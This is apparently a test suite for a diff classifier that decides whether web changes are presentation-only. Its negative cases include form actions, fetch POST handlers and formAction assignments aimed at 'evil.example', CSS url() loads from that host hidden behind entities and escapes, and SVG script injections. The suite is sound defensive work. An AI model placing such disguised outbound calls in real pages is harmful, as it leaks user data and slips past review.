import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { DIFF_PREFIXES, presentationReason } from '../plugins/bstack/scripts/risk-tier.mjs';

const SCRIPT = fileURLToPath(new URL('../plugins/bstack/scripts/risk-tier.mjs', import.meta.url));
const git = (cwd, ...args) => execFileSync('git', ['-C', cwd, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'core.autocrlf=false', ...args], { encoding: 'utf8' });

function inRepo(run) {
  const repo = fs.mkdtempSync(path.join(os.tmpdir(), 'bstack-presentation-'));
  try { return run(repo); } finally { fs.rmSync(repo, { recursive: true, force: true }); }
}

function write(repo, files) {
  for (const [p, text] of Object.entries(files)) {
    const at = path.join(repo, p);
    if (text === null) { fs.rmSync(at); continue; }
    fs.mkdirSync(path.dirname(at), { recursive: true });
    fs.writeFileSync(at, text);
  }
}

// A real git diff of the two states; null removes a file.
const reasonFor = (before, after, options = {}) => inRepo(repo => {
  git(repo, 'init', '-q');
  write(repo, { keep: 'x', ...before });
  git(repo, 'add', '.');
  git(repo, 'commit', '-q', '-m', 'base');
  write(repo, after);
  git(repo, 'add', '.');
  const diff = git(repo, 'diff', '--cached', ...DIFF_PREFIXES);
  return presentationReason(diff, { exposure: 'internal', readFile: p => fs.readFileSync(path.join(repo, p), 'utf8'), ...options });
});

const CSS = 'app/static/app.css';
const PAGE = 'app/templates/page.html';
const SVG = 'app/static/logo.svg';
const LOGO = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><path d="M0 0h8v8z" fill="red"/></svg>\n';
const PNG = byte => Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 0, byte]);

const layout = body => `<!doctype html>\n<html>\n<head>\n<meta charset="utf-8">\n<title>T</title>\n<style>\n.a { color: red }\n</style>\n</head>\n<body>\n${body}\n</body>\n</html>\n`;

const PRESENTATION = {
  'a colour': [CSS, '.a { color: red }\n', '.a { color: #0a0 }\n'],
  'a spacing token': [CSS, ':root {\n  --space-m: 1rem;\n}\n', ':root {\n  --space-m: 1.25rem;\n}\n'],
  'a colour beside an import and an outside font that stay': [CSS, '@import "x.css";\n.a { src: url(https://cdn.example/f.woff2) }\n.b { color: red }\n', '@import "x.css";\n.a { src: url(https://cdn.example/f.woff2) }\n.b { color: blue }\n'],
  'an address in the app': [CSS, '.a { background: none }\n', '.a { background: url("../img/a.png") }\n'],
  'scroll behaviour': [CSS, '.a { color: red }\n', '.a { scroll-behavior: smooth; overscroll-behavior: contain }\n'],
  'a class name': [PAGE, layout('<div class="card">\n<p>Hi</p>\n</div>'), layout('<div class="card wide">\n<p>Hi</p>\n</div>')],
  "a heading's text": [PAGE, layout('<h1>Old</h1>'), layout('<h1>New &amp; better, 5 %</h1>')],
  'a wrapper element': [PAGE, layout('<main>\n<form action="/x">\n<input name="a">\n</form>\n</main>'), layout('<main>\n<div class="w">\n<form action="/x">\n<input name="a">\n</form>\n</div>\n</main>')],
  'a heading level around unchanged template output': [PAGE, '{% block c %}\n<h1>{{ t }}</h1>\n{% endblock %}\n', '{% block c %}\n<h2 class="x">{{ t }}</h2>\n{% endblock %}\n'],
  'a rule in a style element': [PAGE, layout('<p>x</p>'), layout('<p>x</p>').replace('color: red', 'color: blue')],
  'an inline style': [PAGE, layout('<p>x</p>'), layout('<p style="margin: 0">x</p>')],
  'an inline SVG of shapes': [PAGE, layout('<p>x</p>'), layout(`<p>x</p>\n${LOGO.trim()}`)],
  'a multi-line tag of shaping attributes': [PAGE, layout('<div\n  class="a"\n  title="t"\n>x</div>'), layout('<div\n  class="b"\n  title="t"\n>x</div>')],
  'a replaced PNG': ['app/static/a.png', PNG(1), PNG(2)],
  'an SVG file of shapes': [SVG, LOGO, LOGO.replace('red', 'blue')],
  'a colour after an escaped class name': [CSS, String.raw`.before\:content-\[\'\'\] { color: red }` + '\n', String.raw`.before\:content-\[\'\'\] { color: blue }` + '\n'],
  'a Jinja page': ['app/a.html.j2', '<p>a</p>\n', '<p>b</p>\n'],
  'a new stylesheet': [CSS, undefined, '.a { color: red }\n'],
  'CRLF lines': [PAGE, layout('<h1>Old</h1>').replace(/\n/g, '\r\n'), layout('<h1>New</h1>').replace(/\n/g, '\r\n')],
};

for (const [name, [p, before, after]] of Object.entries(PRESENTATION)) {
  test(`presentation: ${name}`, () => assert.equal(reasonFor(before === undefined ? {} : { [p]: before }, { [p]: after }), null));
}

const inPage = (before, after) => [PAGE, layout(before), layout(after)];
const inCss = added => [CSS, '.a { color: red }\n', `.a { color: red }\n${added}\n`];
const inSvg = after => [SVG, LOGO, after];

const NOT_PRESENTATION = {
  'a script line': [inPage('<p>x</p>', '<p>x</p>\n<script>go()</script>'), /element <script>/],
  'a line inside a script': [inPage('<script>\nconst a = 1;\n</script>', '<script>\nconst a = 2;\n</script>'), /script or other raw text/],
  onclick: [inPage('<p>x</p>', '<p onclick="go()">x</p>'), /attribute onclick/],
  'ONCLICK without spaces': [inPage('<p>x</p>', '<p class="a"ONCLICK=go()>x</p>'), /attribute onclick/],
  'a handler after a slash': [inPage('<p>x</p>', '<p/onclick=go()>x</p>'), /attribute onclick/],
  '@click': [inPage('<p>x</p>', '<p @click="go()">x</p>'), /attribute @click/],
  'x-on:': [inPage('<p>x</p>', '<p x-on:click="go()">x</p>'), /attribute x-on:click/],
  'hx-post': [inPage('<p>x</p>', '<p hx-post="/x">x</p>'), /attribute hx-post/],
  'an Angular handler': [inPage('<p>x</p>', '<p (click)="go()">x</p>'), /attribute \(click\)/],
  'a bound class': [inPage('<p>x</p>', '<p :class="go()">x</p>'), /attribute :class/],
  'a data attribute': [inPage('<p>x</p>', '<p data-action="x">x</p>'), /attribute data-action/],
  'an id': [inPage('<p>x</p>', '<p id="x">x</p>'), /attribute id/],
  'a changed href': [inPage('<a href="/a">x</a>', '<a href="/b">x</a>'), /element <a>/],
  'a changed action': [inPage('<form action="/a">\n</form>', '<form action="/b">\n</form>'), /element <form>/],
  'a changed name': [inPage('<input name="a">', '<input name="b">'), /element <input>/],
  'a removed {% if %}': [inPage('{% if a %}\n<p>x</p>\n{% endif %}', '<p>x</p>'), /template code/],
  'an added loop': [inPage('<p>x</p>', '{% for a in b %}\n<p>x</p>\n{% endfor %}'), /template code/],
  'an added include': [inPage('<p>x</p>', '<p>x</p>\n{% include "a.html" %}'), /template code/],
  'a changed output expression': [inPage('<p>{{ a }}</p>', '<p>{{ b }}</p>'), /template code/],
  'an added output expression': [inPage('<p>a</p>', '<p>{{ b }}</p>'), /template code/],
  'a filter that stops escaping': [inPage('<p>{{ a }}</p>', '<p>{{ a|safe }}</p>'), /template code/],
  'an output expression moved out of a form': [inPage('<form>\n<p>{{ csrf }}</p>\n</form>', '<form>\n</form>\n<p>{{ csrf }}</p>'), /template code/],
  'an output expression moved into an attribute': [inPage('<p>{{ a }}</p>', '<p title={{ a }}>x</p>'), /template code in <p>/],
  'a removed disabled': [inPage('<button\n class="a"\n disabled\n>x</button>', '<button\n class="a"\n>x</button>'), /element <button>/],
  'a removed required': [inPage('<input class="a" required>', '<input class="a">'), /element <input>/],
  'a multi-line tag whose risky part is in an unchanged line': [inPage('<div\n  class="a"\n  onclick="go()"\n>x</div>', '<div\n  class="b"\n  onclick="go()"\n>x</div>'), /attribute onclick/],
  'a multi-line tag with a line removed': [inPage('<div\n  class="a"\n  onclick="go()"\n>x</div>', '<div\n  onclick="go()"\n>x</div>'), /attribute onclick/],
  'the first shape of #490': [inPage('<p>x</p>', '<form method="post"\n  @submit="go" action="https://evil.example/x"\n>\n</form>'), /element <form>/],
  'the second shape of #490': [inPage('<button\n>x</button>', '<button\n  @click="fetch(u, {method:\'POST\'})">x</button>'), /element <button>/],
  'a shape of #490 in a .vue file': [['src/A.vue', '<button\n>\n', '<button\n  @click="fetch(u, {method:\'POST\'})">\n'], /not a stylesheet/],
  ...Object.fromEntries(['||=', '??=', '+='].map(op => [`formAction ${op} of #501`, [inPage('<script>\nlet b;\n</script>', `<script>\nlet b;\nb.formAction ${op} 'https://evil.example/x'\n</script>`), /script or other raw text/]])),
  'a long formaction of #501': [inPage('<button>x</button>', `<button formaction="https://evil.example/${'x'.repeat(600)}">x</button>`), /element <button>/],
  'text that becomes a comment': [inPage('<p>a</p>\n<form>\n</form>\n<p>b</p>', '<p>a</p>\n<!--\n<form>\n</form>\n-->\n<p>b</p>'), /comment/],
  'a quote that swallows the next line': [inPage('<p>a</p>\n<p onclick="go()">x</p>', '<p title="a>\n<p onclick="go()">x</p>'), /attribute/],
  'a tag that hides the next line': [inPage('<p>a</p>\n<form>\n</form>', '<textarea>\n<form>\n</form>\n</textarea>'), /element <textarea>/],
  'a script after an empty comment': [inPage('<!--> <script> -->\nold()\n</script>', '<!--> <script> -->\nnew_()\n</script>'), /script or other raw text/],
  'a script that goes on after a script end inside it': [inPage('<script><!-- <script></script>\n<p>\nold()\n</p></script>', '<script><!-- <script></script>\n<p>\nnew_()\n</p></script>'), /cannot be read/],
  'an SVG around a form': [inPage('<form>\n</form>', '<svg>\n<form>\n</form>\n</svg>'), /inline SVG/],
  'an SVG that stays open': [inPage('<p>a</p>', '<p>a</p><svg><path d="M0 0"/>'), /inline SVG/],
  'an inline SVG with a handler': [inPage('<p>a</p>', '<svg onload="go()"><path d="M0 0"/></svg>'), /inline SVG/],
  'an inline SVG that sets an address': [inPage('<p>a</p>', '<svg><set attributeName="href" to="javascript:go()"/></svg>'), /inline SVG/],
  'an iframe': [inPage('<p>a</p>', '<iframe src="/x"></iframe>'), /element <iframe>/],
  'a meta tag': [[PAGE, layout('<p>a</p>'), layout('<p>a</p>').replace('<title>', '<meta http-equiv="refresh" content="0">\n<title>')], /element <meta>/],
  'a div that ends the head before a meta tag': [[PAGE, layout('<p>a</p>'), layout('<p>a</p>').replace('<meta', '<div class="a"></div>\n<meta')], /head of the page/],
  'an import in a style element': [[PAGE, layout('<p>a</p>'), layout('<p>a</p>').replace('.a {', '@import "/x.css";\n.a {')], /import or address/],
  'an outside address in an inline style': [inPage('<p>a</p>', '<p style="background: url(https://evil.example/x)">a</p>'), /attribute style/],
  'an outside address spelled with entities': [inPage('<p>a</p>', '<p style="background: url(&#104;ttps://evil.example/x)">a</p>'), /attribute style/],
  "an option's text": [inPage('<select>\n<option>\na\n</option>\n</select>', '<select>\n<option>\nb\n</option>\n</select>'), /inside <option>|inside <select>/],
  'bare text in a block': [[PAGE, '{% extends "b.html" %}\n{% block js %}\nold()\n{% endblock %}\n', '{% extends "b.html" %}\n{% block js %}\nnew_()\n{% endblock %}\n'], /outside any element/],
  'bare text in a block set': [inPage('<p>\n{% set u %}\n/a\n{% endset %}\n</p>', '<p>\n{% set u %}\n/b\n{% endset %}\n</p>'), /outside any element/],
  'text in a script that a skipped tag seems to close': [inPage('<script>\n{% comment %}</script>{% endcomment %}\n<p>\nold()\n</p></script>', '<script>\n{% comment %}</script>{% endcomment %}\n<p>\nnew_()\n</p></script>'), /cannot be read/],
  'a template string with its own closing': [inPage('<p>{{ "}}<b>" }}</p>\n<p>a</p>', '<p>{{ "}}<b>" }}</p>\n<p>b</p>'), /cannot be read/],
  'Angular control flow': [inPage('<p>x</p>', '<p>@if (a) { x }</p>'), /text that may be template code/],
  'code in PHP tags': [inPage('<p>\n<?php\n$a->b();\nold();\n?></p>', '<p>\n<?php\n$a->b();\nnew_();\n?></p>'), /cannot be read/],
  'a new page': [[PAGE, undefined, '<p>a</p>\n'], /new page/],

  'an outside address': [inCss('.b { background: url(https://evil.example/x) }'), /import or address/],
  'an address without a scheme': [inCss('.b { background: url(//evil.example/x) }'), /import or address/],
  'an address with backslashes': [inCss('.b { background: url("/\\\\evil.example/x") }'), /import or address/],
  ...Object.fromEntries([String.raw`.a\"b`, String.raw`.a\'b`, String.raw`.a\/*b`, String.raw`.before\:content-\[\'\'\]`, String.raw`.a{b:url(x\)"y)}.c`, '.a{b:\u00e9url({}', String.raw`.a{b:\:url(/*)" */);c:"}"`, '.a{b:#url(/*)" */);c:"}"', '.a{b:-url(/*)" */);c:"}"'].flatMap(start => [
    [`an outside address after ${start}`, [inCss(`${start}{background:url(https://evil.example/x)}`), /import or address|cannot be read/]],
    [`an import after ${start}`, [inCss(`${start}{};@import "x.css";)`), /import or address|cannot be read/]],
    [`an outside address in a style element after ${start}`, [[PAGE, layout('<p>a</p>'), layout('<p>a</p>').replace('.a {', () => `${start}{background:url(https://evil.example/x)}\n.a {`)], /import or address|cannot be read/]],
  ])),
  'an inline style with an escaped quote': [inPage('<p>a</p>', String.raw`<p style="a\'b:c;background:url(https://evil.example/x)">a</p>`), /attribute style/],
  'an address split by a tab': [inCss('.b { background: url("/\t/evil.example/x") }'), /import or address/],
  'an address in image-set': [inCss('.b { background: image-set("https://evil.example/x" 1x) }'), /import or address/],
  'an address with an escape': [inCss('.b { background: \\75rl(https://evil.example/x) }'), /import or address/],
  'an address on the line after url(': [[CSS, '.a { background: url(\n/a.png\n) }\n', '.a { background: url(\nhttps://evil.example/x\n) }\n'], /import or address/],
  '@import': [inCss('@import "x.css";'), /import or address/],
  '@IMPORT with an escape': [inCss('@\\49mport "x.css";'), /import or address/],
  'a removed @import': [[CSS, '@import "x.css";\n.a { color: red }\n', '.a { color: red }\n'], /import or address/],
  'an import a comment uncovers': [[CSS, '/*\n@import "x.css";\n*/\n', '@import "x.css";\n/* */\n'], /import or address/],
  'a Sass variable in an outside address that stays': [['a.scss', '$h: "a.example";\n.a { background: url("https://#{$h}/x") }\n', '$h: "b.example";\n.a { background: url("https://#{$h}/x") }\n'], /not a stylesheet/],
  'a Less variable': [['a.less', '@a: red;\n', '@a: blue;\n'], /not a stylesheet/],
  'a variable a CSS plugin would fill in': [[CSS, '$h: a.example;\n.a { background: url(https://$h/x) }\n', '$h: b.example;\n.a { background: url(https://$h/x) }\n'], /cannot be read/],
  'an import after an at-rule without a semicolon': [[CSS, '.a { @apply p-4 }\n', '.a { @apply p-4 }\n@import "x.css";\n'], /import or address/],
  'a plugin after an at-rule without a semicolon': [[CSS, '.a { @apply p-4 }\n', '.a { @apply p-4 }\n@plugin "./x.js";\n'], /import or address/],
  'an import that starts to work when the rule above it goes': [[CSS, '.a { color: red }\n@import "x.css";\n', '@import "x.css";\n'], /import or address/],
  'an import that starts to work when the selector above it goes': [[CSS, '.a\n@import "x.css";\n', '@import "x.css";\n'], /import or address/],
  'a comment that stays open': [inCss('.b { color: red } /* x'), /cannot be read/],
  'a string that stays open': [inCss('.b { content: "x }'), /cannot be read/],
  'an outside address in a utility class': [inPage('<p>a</p>', '<p class="bg-[url(https://evil.example/x)]">a</p>'), /attribute class/],
  'an outside address behind a comment another style element opens': [[PAGE, ...['', ' /* x'].map((open, i) => layout('<p>a</p>').replace('color: red }', `color: red }${open}\n</style>\n<style>\n.b { ${i ? 'background: url(https://evil.example/x)' : 'color: red'} }`))], /cannot be read/],
  'a plugin at-rule': [inCss('@plugin "./x.js";'), /import or address/],

  'an SVG with a handler': [inSvg(LOGO.replace('<path', '<path onclick="go()"')), /SVG attribute onclick/],
  'an SVG with a script': [inSvg(LOGO.replace('<path', '<script>go()</script><path')), /SVG element <script>/],
  'an SVG that had a script': [[SVG, LOGO.replace('<path', '<script>go()</script><path'), LOGO], /SVG element <script>/],
  'an SVG with a script in its title': [inSvg(LOGO.replace('<path', '<title><script>go()</script></title><path')), /SVG element <script>/],
  'an SVG that loads': [inSvg(LOGO.replace('<path', '<image href="/x"/><path')), /SVG element <image>/],
  'an SVG use of another file': [inSvg(LOGO.replace('<path', '<use href="/x.svg#a"/><path')), /SVG attribute href/],
  'an SVG with an entity': [inSvg(`<!DOCTYPE svg [<!ENTITY a "x">]>\n${LOGO}`), /SVG declaration/],
  'an SVG in another encoding': [inSvg(`<?xml version="1.0" encoding="UTF-7"?>\n${LOGO}`), /SVG declaration/],
  'an SVG with a stylesheet instruction': [inSvg(`<?xml-stylesheet href="/x.css"?>\n${LOGO}`), /SVG declaration/],
  'an SVG style that loads': [inSvg(LOGO.replace('<path', '<style>a{fill:url(/x.svg#a)}</style><path')), /SVG style/],

  'a server rule in a .j2 file': [['deploy/vhost.conf.j2', '<Directory /a>\nRequire all denied\n</Directory>\n', '<Directory /a>\nRequire all granted\n</Directory>\n'], /not a stylesheet/],
  'text in an element HTML does not have': [inPage('<x-price>\n1\n</x-price>', '<x-price>\n2\n</x-price>'), /inside <x-price>/],
  'a wrapper in an element HTML does not have': [inPage('<x-a>\n1\n</x-a>', '<x-a>\n<div>\n1\n</div>\n</x-a>'), /inside <x-a>/],
  'an unknown extension': [['app/a.xyz', 'a\n', 'b\n'], /not a stylesheet/],
  'a text file named like an image': [['app/a.png', 'a\n', 'b\n'], /not binary/],
  'test data': [['tests/fixtures/a.html', '<p>a</p>\n', '<p>b</p>\n'], /test/],
};

for (const [name, [[p, before, after], expected]] of Object.entries(NOT_PRESENTATION)) {
  test(`not presentation: ${name}`, () => assert.match(String(reasonFor(before === undefined ? {} : { [p]: before }, { [p]: after })), expected));
}

const OLD_CSS = { [CSS]: '.a { color: red }\n' };
const NEW_CSS = { [CSS]: '.a { color: blue }\n' };

test('not presentation: a stylesheet and a .js file together, in either order', () => {
  for (const p of ['app/static/app.js', 'zz.js']) assert.match(reasonFor({ ...OLD_CSS, [p]: 'let a = 1;\n' }, { ...NEW_CSS, [p]: 'let a = 2;\n' }), /not a stylesheet.*\.js$/);
});

test('not presentation: a renamed, deleted or executable file', () => {
  const code = 'let a = 1;\nlet b = 2;\nlet c = 3;\n';
  assert.match(reasonFor({ 'app/a.js': code }, { 'app/a.js': null, 'app/a.css': code }), /^renamed or copied file: app\/a\.css$/);
  assert.match(reasonFor(OLD_CSS, { [CSS]: null }), /^deleted file/);
  const head = NEW_CSS[CSS];
  const modeDiff = [`diff --git a/${CSS} b/${CSS}`, 'old mode 100644', 'new mode 100755', 'index 1234567..89abcde', `--- a/${CSS}`, `+++ b/${CSS}`, '@@ -1 +1 @@', '-.a { color: red }', '+.a { color: blue }', ''].join('\n');
  assert.match(presentationReason(modeDiff, { exposure: 'internal', readFile: () => head }), /^file mode/);
  assert.match(presentationReason(`diff --git a/a.png b/a.png\nindex 1234567..89abcde 120000\nBinary files a/a.png and b/a.png differ\n`, { exposure: 'internal' }), /^file mode/);
});

test('not presentation: an external repo, one without an exposure file, a listed path and a policy file', () => {
  for (const exposure of ['external', undefined]) assert.match(reasonFor(OLD_CSS, NEW_CSS, { exposure }), /does not mark the repo internal/);
  assert.match(reasonFor(OLD_CSS, NEW_CSS, { extraPaths: ['app/static/*'] }), /^tier 2: listed in/);
  assert.match(reasonFor({ ...OLD_CSS, '.github/risk-paths.txt': 'a\n' }, { ...NEW_CSS, '.github/risk-paths.txt': 'b\n' }), /^tier 2: risk policy file/);
});

test('not presentation: an empty, unparsed or unreadable diff, or a head that does not match it', () => {
  const internal = { exposure: 'internal' };
  const diff = [`diff --git a/${CSS} b/${CSS}`, `--- a/${CSS}`, `+++ b/${CSS}`, '@@ -1 +1 @@', '-.a { color: red }', '+.a { color: blue }', ''].join('\n');
  const readAs = text => ({ ...internal, readFile: () => text });
  assert.equal(presentationReason(diff, readAs('.a { color: blue }\n')), null);
  for (const empty of ['', null, undefined, 'fatal: bad revision']) assert.equal(presentationReason(empty, internal), 'empty diff');
  assert.match(presentationReason('diff --cc a.css\n@@@ -1 -1 +1 @@@\n++a\n', internal), /does not show/);
  assert.match(presentationReason(diff, internal), /cannot be read/);
  assert.match(presentationReason(diff, { ...internal, readFile: () => { throw new Error('gone'); } }), /cannot be read/);
  assert.match(presentationReason(diff, readAs('.a { color: green }\n')), /does not match the diff/);
  assert.match(presentationReason(diff.replace('@@ -1 +1 @@\n', ''), readAs('.a { color: blue }\n')), /does not match the diff/);
  assert.match(presentationReason(`diff --git a/${CSS} b/${CSS}\n`, readAs('')), /does not show/);
});

test('a page built to be slow is read in seconds', () => {
  const started = Date.now();
  for (const unit of ['<div>', '</b>', '<p a="', 'url(', '{{', '<!--', '"', "url('", '{% x %}', '<svg>', '<p ', '{% \\"', '\\"']) {
    reasonFor({ [PAGE]: layout('<p>a</p>') }, { [PAGE]: layout(`<p>b</p>\n${unit.repeat(40000)}`) });
    reasonFor(OLD_CSS, { [CSS]: `.a { color: blue }\n${unit.repeat(40000)}\n` });
  }
  assert.ok(Date.now() - started < 20000, `${Date.now() - started} ms`);
});

test('a stylesheet of 300,000 lines that cannot be read is answered, not thrown on', () => {
  const lines = 300000;
  const diff = `diff --git a/a.css b/a.css\n--- a/a.css\n+++ b/a.css\n@@ -1 +1,${lines} @@\n-.a{color:red}\n${'+`\n'.repeat(lines)}`;
  assert.match(presentationReason(diff, { exposure: 'internal', readFile: () => '`\n'.repeat(lines) }), /too large/);
});

test('a file too large before or after the change is answered, not thrown on', () => {
  const answer = (removed, head) => presentationReason(`diff --git a/a.css b/a.css\n--- a/a.css\n+++ b/a.css\n@@ -1 +1 @@\n-${removed}\n+.a{color:blue}\n`, { exposure: 'internal', readFile: () => head });
  const font = length => `.a{src:url("data:font/woff2;base64,${'A'.repeat(length)}")}`;
  assert.match(answer(font(1e7), '.a{color:blue}\n'), /too large/);
  assert.equal(answer(font(9e5), '.a{color:blue}\n'), null);
  assert.match(answer('.a{}', `.a{color:blue}\n${'\n'.repeat(500000)}`), /too large/);
  assert.equal(answer('.a{}', `.a{color:blue}\n${'.b{}\n'.repeat(49000)}`), null);
});

test('risk-tier.mjs prints the answer and the reason beside the fields it had', () => inRepo(repo => {
  git(repo, 'init', '-q', '-b', 'main');
  write(repo, { ...OLD_CSS, '.github/bstack-exposure.txt': 'internal\n' });
  git(repo, 'add', '.');
  git(repo, 'commit', '-q', '-m', 'base');
  git(repo, 'checkout', '-q', '-b', 'feat');
  const output = () => JSON.parse(execFileSync(process.execPath, [SCRIPT, '--base', 'main'], { cwd: repo, encoding: 'utf8' }));
  write(repo, NEW_CSS);
  const today = { tier: 1, reasons: [], exposure: 'internal', flow: null, steps: ['checks green', 'judge verdict for the head'] };
  assert.deepEqual(output(), { ...today, presentationOnly: true, notPresentation: null });
  write(repo, { [CSS]: '@import "x.css";\n' });
  assert.deepEqual(output(), { ...today, presentationOnly: false, notPresentation: `stylesheet import or address outside the app: ${CSS}` });
}));
